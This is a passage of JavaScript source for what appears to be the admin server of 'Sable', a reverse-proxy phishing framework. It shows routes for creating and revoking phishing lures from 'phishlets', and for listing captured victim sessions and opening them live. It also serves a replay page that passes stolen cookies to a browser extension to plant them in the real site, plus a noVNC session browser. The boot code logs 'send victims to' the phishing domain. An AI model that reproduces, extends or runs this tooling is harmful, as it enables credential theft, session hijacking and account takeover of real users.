    if (!b.token) return json({ error: 'token required' }, 400);
    return json({ revoked: engine.revokeLure(b.token) });
  }
  if (u.pathname.startsWith('/api/live/')) {
    const id = decodeURIComponent(u.pathname.slice('/api/live/'.length));
    try {
      // `copy=1` mints without opening: the operator pastes the URL into a
      // specific browser container, so the jar lands in that container instead
      // of the default one (and gets a longer window for the paste).
      const r = u.searchParams.get('copy') === '1'
        ? await engine.mintLiveLink(id)
        : await engine.openLiveSession(id, { drop: u.searchParams.get('drop') || '' });
      console.log(`${ts()} [admin] ${u.searchParams.get('copy') === '1' ? 'copy' : 'open'} live ${id} -> ${r.url}`);
      if (u.searchParams.get('redirect') === '1') return redirect(r.url);
      return json(r);
    } catch (err) { return json({ error: err.message }, 400); }
  }
  if (u.pathname.startsWith('/api/refresh/')) {
    const id = decodeURIComponent(u.pathname.slice('/api/refresh/'.length));
    try {
      const r = await engine.refreshSession(id);
      console.log(`${ts()} [admin] refresh ${id} -> ${r.status} (+${r.added})`);
      return json(r);
    } catch (err) { return json({ error: err.message }, 400); }
  }
  // Isolated session browser (BitM)
  if (u.pathname === '/api/sb-mode') {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
    const mode = setSbMode(b.mode);
    console.log(`${ts()} [admin] replay default -> ${mode}`);
    return json({ mode });
  }
  // A ticket is what the extension redeems. Minted here so the extension never
  // needs the admin password: the token is the authorisation.
  if (u.pathname.startsWith('/api/replay-ticket/')) {
    const id = decodeURIComponent(u.pathname.slice('/api/replay-ticket/'.length));
    // Two ways in: the extension's key (no Authorization header, so Firefox has
    // no Basic challenge to answer), or the dashboard's own Basic session.
    const expect = ADMIN_PASS ? 'Basic ' + Buffer.from(`${ADMIN_USER}:${ADMIN_PASS}`).toString('base64') : '';
    const withKey = (req.headers['x-sable-key'] || '') === extKey();
    const withBasic = !expect || (req.headers.authorization || '') === expect;
    if (!withKey && !withBasic) return json({ error: 'not authorised' }, 401);
    try {
      const ctx = engine.buildOriginContext(id);
      const ticket = mintReplayTicket(id);
      console.log(`${ts()} [admin] replay ticket ${id} (${ctx.cookies.length} cookies)`);
      return json({ ticket, link: `/rt/${ticket}`, url: ctx.url });
    } catch (err) { return json({ error: err.message }, 409); }
  }
  if (u.pathname === '/api/session-browsers.json') return json(sb.list());
  if (u.pathname.startsWith('/api/session-browser/')) {
    const rest = u.pathname.slice('/api/session-browser/'.length);
    const id = decodeURIComponent(rest.replace(/\/close$/, ''));
    try {
      if (rest.endsWith('/close')) { await sb.close(id); return json({ ok: true, id }); }
      const d = await sb.open(id, { mode: u.searchParams.get('mode') || sbMode() });
      console.log(`${ts()} [admin] session browser ${id} mode ${d && d.mode} -> vnc ${d && d.vncPort}`);
      return json(d);
    } catch (err) { return json({ error: err.message }, 400); }
  }
  if (u.pathname.startsWith('/novnc/')) return serveNovnc(u.pathname.slice('/novnc/'.length), res);
  if (u.pathname === '/sb' || u.pathname.startsWith('/sb/')) {
    const id = decodeURIComponent(u.pathname.replace(/^\/sb\/?/, '').replace(/\/$/, ''));
    return send(200, 'text/html; charset=utf-8', sbViewer(id));
  }

  // legacy paths (back-compat)
  if (u.pathname === '/sessions.json') return json(withReady(engine.listSessions(200, 0)));
  if (u.pathname.startsWith('/session/')) {
    const id = decodeURIComponent(u.pathname.slice('/session/'.length)).replace(/\.json$/, '');
    const d = detailFor(id);
    if (!d) return send(404, 'text/plain', `unknown session ${id}`);
    return json(d);
  }
  if (u.pathname === '/lures.json') return json(engine.listLures());
  if (u.pathname === '/lure/new') {
    try {
      const names = engine.listPhishlets().loaded.map((p) => p.name);
      const phishlet = u.searchParams.get('phishlet') || (names.includes('microsoft') ? 'microsoft' : names[0]);
      return json(engine.createLure({ phishlet, path: '/', label: u.searchParams.get('label') || 'admin' }));
    } catch (err) { return send(400, 'text/plain', `lure failed: ${err.message}`); }
  }
  if (u.pathname === '/lure/revoke') {
    const t = u.searchParams.get('token');
    if (!t) return send(400, 'text/plain', 'token required');
    return json({ revoked: engine.revokeLure(t) });
  }
  if (u.pathname.startsWith('/live/')) {
    const id = decodeURIComponent(u.pathname.slice('/live/'.length));
    try { const r = await engine.openLiveSession(id); return redirect(r.url); }
    catch (err) { return send(400, 'text/plain', `could not open session ${id}: ${err.message}`); }
  }

  if (u.pathname === '/' || u.pathname === '') return send(200, 'text/html; charset=utf-8', page());
  res.writeHead(302, { location: '/' }); res.end();
});

// ------------------------------------------------- isolated browser viewer

const NOVNC_DIR = ['/usr/share/novnc', '/usr/share/webapps/novnc', path.join(ROOT, 'node_modules', 'novnc')]
  .find((d) => { try { return fs.existsSync(path.join(d, 'vnc_lite.html')); } catch (e) { return false; } });
const NOVNC_MIME = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript; charset=utf-8', '.mjs': 'text/javascript; charset=utf-8', '.css': 'text/css; charset=utf-8', '.json': 'application/json', '.svg': 'image/svg+xml', '.png': 'image/png', '.woff2': 'font/woff2' };

function serveNovnc(rel, res) {
  if (!NOVNC_DIR) { res.writeHead(500, { 'content-type': 'text/plain' }); return res.end('noVNC not installed in the image'); }
  const clean = path.normalize(decodeURIComponent(rel || '')).replace(/^([.][.][/\\])+/, '');
  const file = path.join(NOVNC_DIR, clean || 'vnc_lite.html');
  fs.readFile(file, (err, buf) => {
    if (err) { res.writeHead(404, { 'content-type': 'text/plain' }); return res.end('not found'); }
    res.writeHead(200, { 'content-type': NOVNC_MIME[path.extname(file).toLowerCase()] || 'application/octet-stream', 'cache-control': 'no-cache' });
    res.end(buf);
  });
}

// noVNC's lite page connects to `wss://<same host>/<path>`; `path` is our ws route.
function sbViewer(id) {
  const pathParam = encodeURIComponent(`sb/${id}/ws`);
  return '<!doctype html><meta charset="utf-8"><title>Session browser</title>'
    + '<style>html,body{margin:0;height:100%;background:#0b0d12}iframe{border:0;width:100%;height:100%}</style>'
    + `<iframe src="/novnc/vnc_lite.html?path=${pathParam}&autoconnect=1&resize=scale&reconnect=1&reconnect_delay=1500&show_dot=1"></iframe>`;
}

// The page a pasted replay link opens. It only carries the token; the extension
// does the work. Served at /rt/<token> so a link is shareable to any browser
// that has the extension installed.
function replayPageHtml(token, error, info, extId) {
  const target = info ? escapeHtml(String(info.url || '')) : '';
  const count = info ? info.cookies.length : 0;
  const boot = JSON.stringify({ token, extId: extId || '' }).replace(/</g, '\\u003c');
  const body = error
    ? `<p class="bad">${escapeHtml(error)}</p>`
    : `<p id="st">Handing ${count} cookie(s) to the extension…</p>
       <p class="dim">${target}</p>`;
  return `<!doctype html><meta charset="utf-8"><title>Sable replay</title>
<style>
 body{margin:0;min-height:100vh;display:grid;place-items:center;background:#14161c;color:#e8eaf0;font:14px system-ui,sans-serif}
 .box{max-width:520px;padding:28px;text-align:center}
 .dim{color:#9aa2b1;font-size:12px;word-break:break-all}
 .bad{color:#f78b8b} .ok{color:#6ee7a8}
</style>
<div class="box">${body}</div>
<script>
(function () {
  var b = ${boot};
  var st = document.getElementById('st');
  function say(t, c) { if (st) { st.textContent = t; st.className = c || ''; } }
  if (!b.token) return;
  if (!b.extId) { say('No extension paired - open the dashboard once with ?ext=<extension id>.', 'bad'); return; }
  if (!(window.chrome && chrome.runtime && chrome.runtime.id)) { say('The Sable Replay extension is not installed in this browser.', 'bad'); return; }
  var done = false;
  var timer = setTimeout(function () { if (!done) say('No answer from the extension - is it enabled?', 'bad'); }, 4000);
  try {
    chrome.runtime.sendMessage(b.extId, { type: 'sable-replay', ticket: b.token, api: location.origin }, function (r) {
      if (chrome.runtime.lastError) { clearTimeout(timer); return say(chrome.runtime.lastError.message, 'bad'); }
      clearTimeout(timer);
      if (!r || !r.ok) return say((r && r.error) || 'replay failed', 'bad');
      done = true;
      say('Planted ' + r.planted + ' cookie(s) in the real site' + (r.failed.length ? ', ' + r.failed.length + ' failed' : ''), 'ok');
    });
  } catch (err) { say(String(err.message || err), 'bad'); }
})();
</script>`;
}

function escapeHtml(s) {
  return String(s).replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
}

// RFB <-> operator websocket for a session. The WS payload is the raw RFB byte
// stream, so we must frame server->client bytes as WS binary frames and unframe
// client->server frames (this is what websockify does; we folded it in).
function wsFrame(payload, opcode) {
  const len = payload.length;
  let header;
  if (len < 126) header = Buffer.from([0x80 | opcode, len]);
  else if (len < 65536) { header = Buffer.alloc(4); header[0] = 0x80 | opcode; header[1] = 126; header.writeUInt16BE(len, 2); }
  else { header = Buffer.alloc(10); header[0] = 0x80 | opcode; header[1] = 127; header.writeUInt32BE(0, 2); header.writeUInt32BE(len, 6); }
  return Buffer.concat([header, payload]);
}

admin.on('upgrade', (req, socket) => {
  let pathname = '';
  try { pathname = new URL(req.url, 'http://x').pathname; } catch (e) { return socket.destroy(); }
  const m = /^\/sb\/([^/]+)\/ws$/.exec(pathname);
  if (!m) return socket.destroy();
  const rec = sb.get(decodeURIComponent(m[1]));
  if (!rec) { socket.destroy(); return; }
  const accept = crypto.createHash('sha1').update(String(req.headers['sec-websocket-key'] || '') + '258EAFA5-E914-47DA-95CA-C5AB0DC85B11').digest('base64');
  socket.write('HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: ' + accept + '\r\n\r\n');
  socket.setNoDelay(true);

  const vnc = net.connect(rec.vncPort, '127.0.0.1', () => { /* ready */ });
  vnc.setNoDelay(true);
  rec.wss = (rec.wss || 0) + 1;
  rec.lastActivity = Date.now();
  let closed = false;
  const done = () => {
    if (closed) return;
    closed = true;
    rec.wss = Math.max(0, (rec.wss || 1) - 1); rec.lastActivity = Date.now();
    try { vnc.destroy(); } catch (e) { /* */ }
    try { socket.destroy(); } catch (e) { /* */ }
  };

  // server -> client: wrap each RFB chunk in one WS binary frame
  vnc.on('data', (buf) => { if (!closed) { try { socket.write(wsFrame(buf, 0x2)); } catch (e) { done(); } } });

  // client -> server: unframe WS messages -> RFB
  let acc = Buffer.alloc(0);
  socket.on('data', (chunk) => {
    acc = Buffer.concat([acc, chunk]);
    while (acc.length >= 2) {
      const b0 = acc[0], b1 = acc[1];
      const op = b0 & 0x0f, masked = b1 & 0x80;
      let len = b1 & 0x7f, off = 2;
      if (len === 126) { if (acc.length < 4) return; len = acc.readUInt16BE(2); off = 4; }
      else if (len === 127) { if (acc.length < 10) return; len = acc.readUInt32BE(2) * 0x100000000 + acc.readUInt32BE(6); off = 10; }
      const maskOff = off, payOff = masked ? off + 4 : off;
      if (acc.length < payOff + len) return;
      let payload = acc.slice(payOff, payOff + len);
      if (masked) {
        const key = acc.slice(maskOff, maskOff + 4);
        const un = Buffer.allocUnsafe(len);
        for (let i = 0; i < len; i++) un[i] = payload[i] ^ key[i & 3];
        payload = un;
      }
      acc = acc.slice(payOff + len);
      if (op === 0x8) { try { socket.write(wsFrame(Buffer.alloc(0), 0x8)); } catch (e) { /* */ } return done(); }
      else if (op === 0x9) { try { socket.write(wsFrame(payload, 0xA)); } catch (e) { /* */ } }
      else if (op === 0xA) { /* pong */ }
      else { try { vnc.write(payload); } catch (e) { /* */ } }
    }
  });

  vnc.on('close', done); socket.on('close', done);
  vnc.on('error', done); socket.on('error', done);
});


// -------------------------------------------------------------------- boot

function daysUntil(dateStr) {
  if (!dateStr) return null;
  const t = new Date(dateStr).getTime();
  if (!t) return null;
  return Math.round((t - Date.now()) / 86400000);
}

function startCertRenewal() {
  const cfOk = !!(setup.cfToken);
  const check = async () => {
    try {
      const dd = daysUntil(setup.domainExpiry);
      if (dd !== null && dd <= 30) console.log(`${ts()} [domain] ${setup.baseDomain} expires in ${dd} days — renew at the registrar (auto-renew ON)`);
      const report = engine.certReport();
      const leaf = report.find((c) => c.domain === setup.baseDomain);
      if (!leaf) return;
      if (leaf.daysLeft > 30) return;
      if (!cfOk) return console.log(`${ts()} [cert] ${leaf.domain} expires in ${leaf.daysLeft}d but no cfToken — cannot auto-renew`);
      console.log(`${ts()} [cert] renewing ${leaf.domain} (${leaf.daysLeft}d left)`);
      await engine.issueCert({ domain: setup.baseDomain, challenge: 'dns-01', staging: false });
      console.log(`${ts()} [cert] renewed`);
    } catch (err) { console.log(`${ts()} [cert] renewal failed: ${err.message}`); }
  };
  check();
  setInterval(check, 12 * 3600 * 1000);
}

(async () => {
  console.log(`Sable (headless)  home=${dataRoot()}  domain=${setup.baseDomain}`);
  await engine.start();
  buildRealHosts();
  sb.start();
  startCertRenewal();
  console.log(`${ts()} [boot] proxy listening :${engine.httpsPort} (https) and :${engine.httpPort} (http)`);
  console.log(`${ts()} [boot] dashboard auth: user "${ADMIN_USER}" (password from ${ADMIN_PASS_SRC})`);
  admin.listen(ADMIN_PORT, ADMIN_BIND, () => {
    console.log(`${ts()} [boot] admin on http://${ADMIN_BIND}:${ADMIN_PORT}  (ssh -L ${ADMIN_PORT}:127.0.0.1:${ADMIN_PORT} user@host)`);
    console.log(`${ts()} [boot] live-session injector port = ${setup.livePort || 'ephemeral'} (firewall it for remote opens)`);
  });
  console.log(`${ts()} [boot] ready - send victims to https://${setup.baseDomain}/?l=...`);
  startKeepalive();
  startPrune();
})().catch((err) => {
  console.error(`${ts()} [FATAL] ${err.stack || err.message}`);
  process.exit(1);
});

let closing = false;
async function shutdown(signal) {
  if (closing) return;
  closing = true;
  console.log(`${ts()} [shutdown] ${signal}`);
  try { admin.close(); } catch (e) { /* */ }
  try { await sb.stop(); } catch (e) { /* */ }
  try { await engine.stop(); } catch (e) { /* */ }
  process.exit(0);
}
process.on('SIGINT', () => shutdown('SIGINT'));
process.on('SIGTERM', () => shutdown('SIGTERM'));

admin.on('clientError', (err, sock) => { try { sock.destroy(); } catch (e) { /* */ } });
admin.on('error', (err) => console.error(`${ts()} [admin] ${err.message}`));
